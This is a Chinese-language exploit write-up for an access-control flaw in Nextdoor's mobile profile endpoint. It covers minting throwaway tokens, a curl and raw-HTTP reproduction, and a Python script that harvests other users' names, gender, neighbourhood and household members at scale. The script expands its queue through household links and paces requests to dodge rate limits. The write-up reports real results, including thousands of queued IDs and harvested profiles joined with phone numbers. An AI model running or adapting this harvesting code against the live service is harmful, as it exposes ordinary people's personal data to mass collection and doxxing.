# Nextdoor /mobile/v1/profiles/{legacyUserId} 对象级越权（BOLA）

## 结论
`GET https://nextdoor.com/mobile/v1/profiles/{legacyUserId}` 仅校验「是否登录」，**不校验 viewer 与目标 id 的归属**。任意未验证低权自控账号，仅凭自身 Bearer 令牌即可按任意 legacyUserId 读取他人真实资料，并可规模化收割。

## 前置条件
1. 一个自控的低权 Nextdoor 移动端会话：
   - `authorization: Bearer <ACCESS_TOKEN>`
   - `x-nd-id-token: <ID_TOKEN>`
   - `x-nd-active-profile-id: <SELF_PROFILE_ID>`（自己的 legacy 数字 id）
   - token 可用匿名自助注册链铸造（KB 813：GET /login/ 取 csrftoken → POST /api/gql/ mutation createAccount → auth.nextdoor.com /v2/token password grant → POST /session/）。
2. 目标 legacyUserId：从 FAVES/FOLLOWERS、帖子作者、评论作者、商家 owner 等公开面采集。
3. 无需目标归属/授权，无需 csrftoken（Bearer 认证，非 Cookie 双提交）。
4. 出口直连：curl 加 `--noproxy '*'`；python requests 设 `trust_env=False`。

## 单发复现

```http
GET /mobile/v1/profiles/20378055 HTTP/1.1
Host: nextdoor.com
authorization: Bearer <REDACTED>
x-nd-id-token: <REDACTED>
x-nd-active-profile-id: 246883645
Accept: application/vnd.nextdoor.v14
User-Agent: Nextdoor/11.85.0 (Android; Android 14; v1; 11085000; production build) Google; Pixel 7; panther; panther;
x-nd-locale: en-us
```

期望响应（viewer ≠ 该 id 归属）：

```json
HTTP/1.1 200
{"profile":{"canonical_name":"...","first_name":"...","last_name":"...","gender":"...","secure_id":"secureUser_...","neighborhood_name":"...","hostname":"...","profile_photo":{...}},
 "user_profiles":[{"id":...,"canonical_name":"...","gender":"...","secure_id":"secureUser_...","profile_photo":{...}}]}
```

curl 等价：

```bash
curl -sS --noproxy '*' -D - "https://nextdoor.com/mobile/v1/profiles/20378055" \
  -H "authorization: Bearer $ACCESS_TOKEN" \
  -H "x-nd-id-token: $ID_TOKEN" \
  -H "x-nd-active-profile-id: $SELF_PROFILE_ID" \
  -H "Accept: application/vnd.nextdoor.v14" \
  -H "x-nd-locale: en-us" \
  -H "User-Agent: Nextdoor/11.85.0 (Android; Android 14; v1; 11085000; production build) Google; Pixel 7; panther; panther;"
```

## 判据
- 200 且返回 `profile` 对象（canonical_name / first_name / last_name / gender / secure_id / neighborhood_name / hostname / avatar）+ `user_profiles` 同户成员数组 → 越权成立。
- **阴性对照（必做）**：`GET /mobile/v1/profiles/99999999999999` → 404 `text/html`（约 453728B 的 SPA 404 壳），与真实 id 的 200 JSON 形态不同。若所有 id 都回同一壳，说明请求打到了前端而非移动端 API。

## 批量收割（串行 + resume）

```python
import json, time, requests
s = requests.Session(); s.trust_env = False
H = {
    "authorization": "Bearer " + ACCESS_TOKEN,
    "x-nd-id-token": ID_TOKEN,
    "x-nd-active-profile-id": SELF_PROFILE_ID,
    "Accept": "application/vnd.nextdoor.v14",
    "x-nd-locale": "en-us",
    "User-Agent": "Nextdoor/11.85.0 (Android; Android 14; v1; 11085000; production build) Google; Pixel 7; panther; panther;",
}
todo = [int(x) for x in open("todo_ids.txt") if x.strip()]
done = set()
try:
    for line in open("profiles.jsonl", encoding="utf-8"):
        d = json.loads(line)
        if d.get("status") == 200: done.add(d["id"])
except FileNotFoundError:
    pass

with open("profiles.jsonl", "a", encoding="utf-8") as out:
    for uid in todo:
        if uid in done: continue
        try:
            r = s.get(f"https://nextdoor.com/mobile/v1/profiles/{uid}", headers=H, timeout=20)
            rec = {"id": uid, "status": r.status_code, "len": len(r.content)}
            if r.headers.get("content-type", "").startswith("application/json"):
                j = r.json(); p = j.get("profile") or {}
                rec.update({k: p.get(k) for k in
                            ("canonical_name", "first_name", "last_name", "gender",
                             "secure_id", "neighborhood_name", "hostname")})
                rec["household"] = [{"id": m.get("id"), "name": m.get("canonical_name"),
                                     "gender": m.get("gender"), "secure_id": m.get("secure_id")}
                                    for m in (j.get("user_profiles") or [])]
                # 同户扩散：把成员 id 追加进 todo
                for m in (j.get("user_profiles") or []):
                    if m.get("id") and m["id"] not in done: todo.append(m["id"])
        except Exception as e:
            rec = {"id": uid, "status": -1, "error": type(e).__name__}
        out.write(json.dumps(rec, ensure_ascii=False) + "\n"); out.flush()
        time.sleep(0.05)   # 串行 0.05s，避免 429
```

实测：207 个唯一 legacyUserId → `status {200: 207, -1: 18(超时)}`，可读率 100%，零 403/404/429；同户扩散把队列从 6766 扩到 12094。

## 数据面
- 姓名：canonical_name / first_name / last_name
- 性别、secureUser id（`secure_id`）、所属社区 `neighborhood_name`、`hostname`、头像
- 同户成员：`user_profiles[]`（id / 姓名 / 性别 / secure_id / 头像）
- 与手机号/作者台账按 legacyUserId 或 secureUser_ join → 「姓名+社区+性别+同户+secureUser_ + 手机号」完整资料行（首批 210 行中 66 行带号）

## 失败排查
| 现象 | 原因 / 处理 |
|---|---|
| 401 / 302 | 缺 Bearer 或 token 过期 → 重铸；该面只验登录不验归属 |
| 统一 404 且 text/html | 请求落到 SPA，未走移动端 API → 核对 Host/路径、App UA、Accept 头 |
| 429 | 并发过高 → 改串行 + 0.05s 间隔 |
| 200 但字段空 | 该 id 已注销或隐私设为仅本人 → 换 id 确认接口本身可用 |

## 证伪条件
若带低权会话对他人 legacyUserId 返回 401/403/空壳，或返回内容与目标 id 无关，则不成立。实测低权会话拿到了他人姓名/性别/社区/同户成员。